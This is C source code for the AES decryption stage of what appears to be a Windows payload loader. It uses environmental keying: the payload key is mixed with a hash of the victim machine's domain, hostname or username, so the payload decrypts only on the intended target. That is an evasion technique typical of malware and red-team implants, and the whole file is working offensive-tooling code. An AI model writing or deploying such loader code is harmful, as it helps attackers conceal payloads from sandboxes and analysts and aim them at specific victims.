#include "pipeline/aes.h"
#include "config.h"
#include "loader_types.h"
#include "instance.h"
#include "lib/aes.h"
#include "lib/cstdlib.h"
#include "lib/hashing.h"
#include "lib/log.h"

#if AES_KEYING != AES_KEYING_NONE
static void derive_environment_key(const CHAR *value, BYTE out[16]) {
    CHAR buf[257];
    SIZE_T i = 0;
    while (value[i] && i < 255) {
        buf[i] = value[i];
        i++;
    }

    buf[i] = '\x01';
    buf[i + 1] = 0;
    unsigned long long h1 = djb2A(buf);

    buf[i] = '\x02';
    unsigned long long h2 = djb2A(buf);

    for (int j = 0; j < 8; j++) out[j] = (BYTE)(h1 >> (j * 8));
    for (int j = 0; j < 8; j++) out[8 + j] = (BYTE)(h2 >> (j * 8));
}

static BOOL get_keying_value(CHAR *buf, DWORD size) {
#if AES_KEYING == AES_KEYING_DOMAIN
    return GetComputerNameExA(ComputerNameDnsDomain, buf, &size);
#elif AES_KEYING == AES_KEYING_HOSTNAME
    return GetComputerNameA(buf, &size);
#elif AES_KEYING == AES_KEYING_USERNAME
    return GetUserNameA(buf, &size);
#else
#error "unsupported AES environmental keying method"
#endif
}
#endif

static BOOL get_payload_key(PInstance inst, BYTE out[16]) {
    Result result = instance_get_exact(inst, PIPELINE_AES_KEY, out, 16);
    if (RESULT_FAILED(result)) return FALSE;
#if AES_KEYING != AES_KEYING_NONE
    CHAR environment_value[257] = {0};
    if (!get_keying_value(environment_value, sizeof(environment_value))) return FALSE;

    BYTE environment_key[16];
    derive_environment_key(environment_value, environment_key);
    for (int i = 0; i < 16; i++) out[i] ^= environment_key[i];
#endif
    return TRUE;
}

Result decode_aes(IN PInstance inst, IN PBYTE input, IN SIZE_T input_len, OUT PBYTE *output, OUT SIZE_T *output_len) {
    if (inst == NULL || input == NULL || output == NULL || output_len == NULL) {
        return RESULT_APP("invalid AES decode parameters");
    }
    if (input_len <= AES_BLOCK_SIZE || (input_len - AES_BLOCK_SIZE) % AES_BLOCK_SIZE != 0) {
        return RESULT_APP("AES input must contain an IV and complete payload blocks");
    }

    BYTE key[16];
    if (!get_payload_key(inst, key)) {
        return RESULT_APP("payload key environment lookup failed");
    }

    SIZE_T encrypted_len = input_len - AES_BLOCK_SIZE;
    AES_CTX ctx;
    Result result = aes_init(&ctx, key, input);
    if (RESULT_FAILED(result)) {
        RtlSecureZeroMemory(key, sizeof(key));
        return result;
    }

    result = aes_decrypt(&ctx, input + AES_BLOCK_SIZE, encrypted_len);
    RtlSecureZeroMemory(key, sizeof(key));
    if (RESULT_FAILED(result)) return result;
    if (encrypted_len < PIPELINE_AES_LENGTH_SIZE) {
        return RESULT_APP("AES plaintext is missing its length header");
    }

    PBYTE plaintext = input + AES_BLOCK_SIZE;
    unsigned long long original_len = 0;
    for (int i = 0; i < PIPELINE_AES_LENGTH_SIZE; i++) {
        original_len |= (unsigned long long)plaintext[i] << (i * 8);
    }

    SIZE_T available = encrypted_len - PIPELINE_AES_LENGTH_SIZE;
    if (original_len > available) {
        return RESULT_APP("AES plaintext length exceeds the decrypted buffer");
    }
    SIZE_T padding_len = available - (SIZE_T)original_len;
    if (padding_len > PIPELINE_AES_MAX_PADDING) {
        return RESULT_APP("AES plaintext has excessive padding");
    }
    for (SIZE_T i = 0; i < padding_len; i++) {
        if (plaintext[PIPELINE_AES_LENGTH_SIZE + (SIZE_T)original_len + i] != 0) {
            return RESULT_APP("AES plaintext has invalid padding");
        }
    }

    if (original_len != 0) {
        mem_cpy(input, plaintext + PIPELINE_AES_LENGTH_SIZE, (SIZE_T)original_len);
    }

    *output = input;
    *output_len = (SIZE_T)original_len;

    DSUCC("decode_aes: decrypted %I64u bytes", original_len);
    return RESULT_OK;
}
